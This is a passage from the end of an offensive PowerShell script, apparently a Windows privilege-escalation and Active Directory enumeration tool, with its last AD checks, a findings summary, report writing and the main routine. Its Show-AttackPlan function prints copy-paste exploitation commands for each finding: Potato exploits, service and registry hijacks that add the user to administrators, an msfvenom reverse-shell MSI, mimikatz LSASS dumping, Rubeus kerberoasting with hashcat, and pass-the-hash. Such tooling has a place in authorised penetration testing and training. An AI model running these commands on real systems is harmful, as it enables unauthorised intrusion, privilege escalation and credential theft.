                Add-Result 'J9' 'gMSA Readable' 'VULNERABLE' "$sam managed password readable" ''
            } else {
                Write-Invest "gMSA present: $sam (password blob not readable by this token)" `
                    -Cmd '([adsisearcher]''(objectClass=msDS-GroupManagedServiceAccount)'').FindAll().Properties.samaccountname'
                Add-Result 'J9' 'gMSA' 'INVESTIGATE' "$sam present (pw not readable)" ''
            }
        }
    } else {
        Write-Ok "No gMSA accounts found"
        Add-Result 'J9' 'gMSA' 'NOT_VULN' 'none' ''
    }

    # ---- J10. ACL abuse paths (PowerView only) ---------------------------------
    Write-Section "J10. ACL Abuse Paths"
    if ($script:PowerViewLoaded) {
        try {
            $acl = Find-InterestingDomainAcl -ResolveGUIDs -ErrorAction SilentlyContinue |
                   Where-Object { $_.IdentityReferenceName -and $_.ActiveDirectoryRights -match 'GenericAll|GenericWrite|WriteDacl|WriteOwner|AllExtendedRights|ForceChangePassword' }
            if ($acl) {
                $n = 0
                foreach ($a in $acl) {
                    if ($n -ge $cap) { Write-Info "  ... (more, see transcript)"; break }
                    Write-Found "ACL: $($a.IdentityReferenceName) has $($a.ActiveDirectoryRights) over $($a.ObjectDN)" `
                        -Cmd 'Find-InterestingDomainAcl -ResolveGUIDs   # (PowerView)'
                    $n++
                }
                Add-Result 'J10' 'ACL Abuse Path' 'INVESTIGATE' "$(@($acl).Count) interesting ACE(s) - review for takeover edge" $vaultAcl
            } else {
                Write-Ok "PowerView found no interesting ACL edges"
                Add-Result 'J10' 'ACL Abuse Path' 'NOT_VULN' 'none found' ''
            }
        } catch {
            Write-CmdErr "Find-InterestingDomainAcl failed: $($_.Exception.Message)"
        }
    } else {
        Write-Invest "PowerView.ps1 not loaded - ACL edge analysis skipped (drop PowerView.ps1 next to this script, or run BloodHound)" `
            -Cmd '. .\PowerView.ps1; Find-InterestingDomainAcl -ResolveGUIDs'
        Add-Result 'J10' 'ACL Abuse Path' 'INVESTIGATE' 'PowerView absent - run manually for ACL edges' $vaultAcl
    }

    # ---- J11. Domain trusts ----------------------------------------------------
    Write-Section "J11. Domain Trusts"
    $trusts = Invoke-AdSearch '(objectClass=trustedDomain)' @('cn','trustDirection')
    if ($trusts) {
        foreach ($t in $trusts) {
            Write-Invest "Trust: $(Get-AdProp $t 'cn') (direction=$(Get-AdProp $t 'trustDirection'))" `
                -Cmd '([adsisearcher]''(objectClass=trustedDomain)'').FindAll().Properties.cn'
            Add-Result 'J11' 'Domain Trust' 'INVESTIGATE' "$(Get-AdProp $t 'cn')" ''
        }
    } else {
        Write-Ok "No domain trusts (standalone domain)"
        Add-Result 'J11' 'Domain Trusts' 'NOT_VULN' 'none' ''
    }
}

# ==============================================================================
# SUMMARY & ATTACK PLAN
# ==============================================================================

function Show-Summary {
    Write-Host ""
    Write-Host $SEP -ForegroundColor White
    Write-Host "  FINDINGS SUMMARY" -ForegroundColor White
    Write-Host $SEP -ForegroundColor White

    $vuln = 0; $inv = 0; $clean = 0; $err = 0
    foreach ($pass in @('VULNERABLE','INVESTIGATE','NOT_VULN','CMD_ERROR')) {
        foreach ($r in $script:Results) {
            if ($r.Status -ne $pass) { continue }
            switch ($r.Status) {
                'VULNERABLE'  { Write-Host ("  [VULNERABLE]   {0,-5} {1,-30} {2}" -f $r.Num,$r.Name,$r.Detail) -ForegroundColor Red;     $vuln++ }
                'INVESTIGATE' { Write-Host ("  [INVESTIGATE]  {0,-5} {1,-30} {2}" -f $r.Num,$r.Name,$r.Detail) -ForegroundColor Yellow;  $inv++ }
                'NOT_VULN'    { $clean++ }
                'CMD_ERROR'   { Write-Host ("  [CMD ERROR]    {0,-5} {1,-30} {2}" -f $r.Num,$r.Name,$r.Detail) -ForegroundColor Magenta; $err++ }
            }
            if ($r.Status -eq 'VULNERABLE' -or $r.Status -eq 'INVESTIGATE') { Write-VaultRef $r.Vault }
        }
    }

    Write-Host $SEP -ForegroundColor White
    Write-Host ("  VULNERABLE: {0}  |  INVESTIGATE: {1}  |  NOT VULN: {2}  |  CMD ERROR: {3}" -f $vuln,$inv,$clean,$err) -ForegroundColor White
    Write-Host $SEP -ForegroundColor White
}

# Prioritised, copy-paste exploitation steps for confirmed VULNERABLE findings.
function Show-AttackPlan {
    $lines = [System.Collections.Generic.List[string]]::new()
    $n = 0
    foreach ($r in $script:Results) {
        if ($r.Status -ne 'VULNERABLE') { continue }
        switch -Wildcard ($r.Name) {
            'Potato Eligibility' {
                $n++
                if (Test-BuildGte 17763) { $lines.Add("  $n. [$($r.Name)] PrintSpoofer.exe -i -c cmd  OR  GodPotato.exe -cmd `"cmd /c whoami`"") }
                else                     { $lines.Add("  $n. [$($r.Name)] JuicyPotato.exe -t * -p cmd.exe -l 9999 -c {CLSID}") }
            }
            'Token Privileges' {
                $n++; $lines.Add("  $n. [$($r.Name)] $($r.Detail) - see vault note for the matching abuse")
            }
            'Weak Service Binary Perms' {
                $n++; $lines.Add("  $n. [$($r.Name)] Overwrite binary -> sc.exe stop <svc> && sc.exe start <svc>  ($($r.Detail))")
            }
            'Unquoted Service Paths' {
                $n++; $lines.Add("  $n. [$($r.Name)] Plant intercept exe in writable dir -> restart service  ($($r.Detail))")
            }
            'Modifiable Service Config' {
                $n++; $lines.Add("  $n. [$($r.Name)] sc.exe config <svc> binpath= `"cmd /c net localgroup administrators $($script:CurrentUser) /add`" && sc.exe start <svc>")
            }
            'Service Registry ACL' {
                $n++; $lines.Add("  $n. [$($r.Name)] reg add HKLM\SYSTEM\CurrentControlSet\Services\<svc> /v ImagePath /d C:\Temp\r.exe /f && sc.exe start <svc>")
            }
            'AlwaysInstallElevated' {
                $n++; $lines.Add("  $n. [$($r.Name)] msfvenom -f msi -p windows/x64/shell_reverse_tcp LHOST=X LPORT=Y -o e.msi ; msiexec /quiet /qn /i e.msi")
            }
            'AutoRun Registry' {
                $n++; $lines.Add("  $n. [$($r.Name)] Point writable autorun value at payload -> wait for logon")
            }
            'Startup Folder Abuse' {
                $n++; $lines.Add("  $n. [$($r.Name)] Copy payload into all-users startup -> wait for admin logon")
            }
            'AutoLogon Credentials' {
                $n++; $lines.Add("  $n. [$($r.Name)] $($r.Detail) -> runas /user:<user> cmd.exe  OR  evil-winrm")
            }
            'Group Membership' {
                $n++; $lines.Add("  $n. [$($r.Name)] $($r.Detail) - see vault note for the group-specific escalation")
            }
            'WDigest Authentication' {
                $n++; $lines.Add("  $n. [$($r.Name)] mimikatz 'privilege::debug' 'sekurlsa::wdigest' -> plaintext from LSASS")
            }
            'HiveNightmare' {
                $n++; $lines.Add("  $n. [$($r.Name)] Copy SAM/SYSTEM from a VSS shadow -> secretsdump.py -sam sam -system system LOCAL")
            }
            'PrintNightmare' {
                $n++; $lines.Add("  $n. [$($r.Name)] CVE-2021-34527 PoC (SharpPrintNightmare / Invoke-Nightmare) -> add local admin")
            }
            'Writable PATH Dir' {
                $n++; $lines.Add("  $n. [$($r.Name)] Drop hijack DLL/exe in $($r.Detail) -> triggered on next dependent load")
            }
            'Writable Program Dir' {
                $n++; $lines.Add("  $n. [$($r.Name)] Plant hijack DLL in $($r.Detail) -> restart the owning service/app")
            }
            'GPP cPassword' {
                $n++; $lines.Add("  $n. [$($r.Name)] gpp-decrypt <cpassword> (Kali) -> reuse cleartext credential")
            }
            'AV / Defender Status' {
                $n++; $lines.Add("  $n. [$($r.Name)] RTP off - drop payload directly, no obfuscation needed")
            }
            'Kerberoastable' {
                $n++; $lines.Add("  $n. [$($r.Name)] .\Rubeus.exe kerberoast /nowrap /outfile:kerb.hash -> hashcat -m 13100 kerb.hash rockyou.txt  ($($r.Detail))")
            }
            'AS-REP Roastable' {
                $n++; $lines.Add("  $n. [$($r.Name)] .\Rubeus.exe asreproast /nowrap /outfile:asrep.hash -> hashcat -m 18200 asrep.hash rockyou.txt  ($($r.Detail))")
            }
            'Domain Cred in Description' {
                $n++; $lines.Add("  $n. [$($r.Name)] Reuse credential -> runas /user:<user> cmd  OR  evil-winrm -i <DC> -u <user> -p <pass>  ($($r.Detail))")
            }
            'LAPS Readable' {
                $n++; $lines.Add("  $n. [$($r.Name)] Use recovered local admin password -> psexec/winrm as .\Administrator  ($($r.Detail))")
            }
            'gMSA Readable' {
                $n++; $lines.Add("  $n. [$($r.Name)] Compute NT hash from msDS-ManagedPassword (gMSADumper/DSInternals) -> pass-the-hash  ($($r.Detail))")
            }
            default { }
        }
    }

    if ($lines.Count -eq 0) { return }
    Write-Host ""
    Write-Host $SEP -ForegroundColor White
    Write-Host "  PRIORITISED ATTACK PLAN" -ForegroundColor White
    Write-Host $SEP -ForegroundColor White
    foreach ($l in $lines) { Write-Host $l -ForegroundColor Red }
    Write-Host $SEP -ForegroundColor White
}

function Write-ReportFile {
    if ($NoFileOutput) { return }
    $path = $OutFile
    if (-not $path) { $path = Join-Path (Get-Location).Path 'windows_privesc_unified_report.txt' }
    try {
        $sb = [System.Text.StringBuilder]::new()
        [void]$sb.AppendLine("Windows PrivEsc Unified - Report")
        [void]$sb.AppendLine("Host: $($env:COMPUTERNAME)  User: $($script:WhoamiFull)  Build: $($script:BuildNum)  Date: $(Get-Date)")
        [void]$sb.AppendLine(('=' * 78))
        foreach ($r in $script:Results) {
            if ($r.Status -eq 'NOT_VULN') { continue }
            [void]$sb.AppendLine(("{0,-12} {1,-6} {2,-30} {3}" -f $r.Status,$r.Num,$r.Name,$r.Detail))
            if ($r.Vault) { [void]$sb.AppendLine("             -> $($r.Vault)") }
        }
        [System.IO.File]::WriteAllText($path, $sb.ToString(), [System.Text.UTF8Encoding]::new($false))
        Write-Info "Report written: $path"
    } catch {
        Write-CmdErr "Could not write report file: $($_.Exception.Message)"
    }
}

# ==============================================================================
# MAIN
# ==============================================================================

# Linux parity: Linux_unified.sh tees ALL output (findings AND the [CMD] lines)
# to a log file via `exec > >(tee ...)`. On Windows the equivalent is a PowerShell
# transcript, which (on v5.0+, required above) captures Write-Host too - so every
# "ran:" command line prints to the screen AND is saved to the log. Best-effort:
# a locked-down box where the transcript can't start must not abort the sweep.
$script:TranscriptPath = $null
if (-not $NoFileOutput) {
    if ($OutFile) {
        $logDir  = Split-Path $OutFile -Parent
        if (-not $logDir) { $logDir = (Get-Location).Path }
        $logBase = [System.IO.Path]::GetFileNameWithoutExtension($OutFile)
        $script:TranscriptPath = Join-Path $logDir "$logBase`_transcript.txt"
    } else {
        $script:TranscriptPath = Join-Path (Get-Location).Path 'windows_privesc_unified_transcript.txt'
    }
    try {
        Start-Transcript -Path $script:TranscriptPath -Force -ErrorAction Stop | Out-Null
    } catch {
        $script:TranscriptPath = $null
        Write-CmdErr "Could not start transcript log: $($_.Exception.Message) (output is screen-only)"
    }
}

Invoke-Preflight
Show-Banner

# Group A - Services
Test-UnquotedServices
Test-ServiceBinaryPerms
Test-ServiceConfig
Test-ServiceRegistryACL
Test-ServiceAccounts

# Group B - Token & Groups
Test-TokenPrivileges
Test-PotatoEligibility
Test-GroupMembership
Test-LocalAdmins
Test-AllLocalGroups

# Group C - Scheduled Tasks
Test-ScheduledTaskPerms

# Group D - Registry
Test-AlwaysInstallElevated
Test-AutoRunRegistry
Test-AutoLogon
Test-RegistryCredentials

# Group E - Credential Hunting
Test-StoredCredentials
Test-GPPPasswords
Test-CredentialFiles
Test-BrowserCreds
Test-LsassPosture

# Group F - Filesystem
Test-PathHijack
Test-WritableProgramDirs
Test-StartupFolders
Test-SensitiveFiles

# Group G - CVE Quick Checks
Test-HiveNightmare
Test-PrintNightmare
Test-MS17010
Test-MS16032
Test-VulnerableDrivers

# Group H - Environment
Test-OSPatchLevel
Test-UACConfig
Test-AppLockerMode
Test-AVStatus
Test-InstalledApps
Test-ListeningPorts
Test-NetworkShares
Test-MountedDrives
Test-ShadowCopies

# Group I - Advanced / Context
Test-RpcServices
Test-WindowsSearch
Test-GroupPolicy

Test-ActiveDirectory

Show-Summary
Show-AttackPlan
Write-ReportFile

if ($script:TranscriptPath) {
    Write-Info "Full transcript (findings + commands) saved: $script:TranscriptPath"
    try { Stop-Transcript | Out-Null } catch { }
}
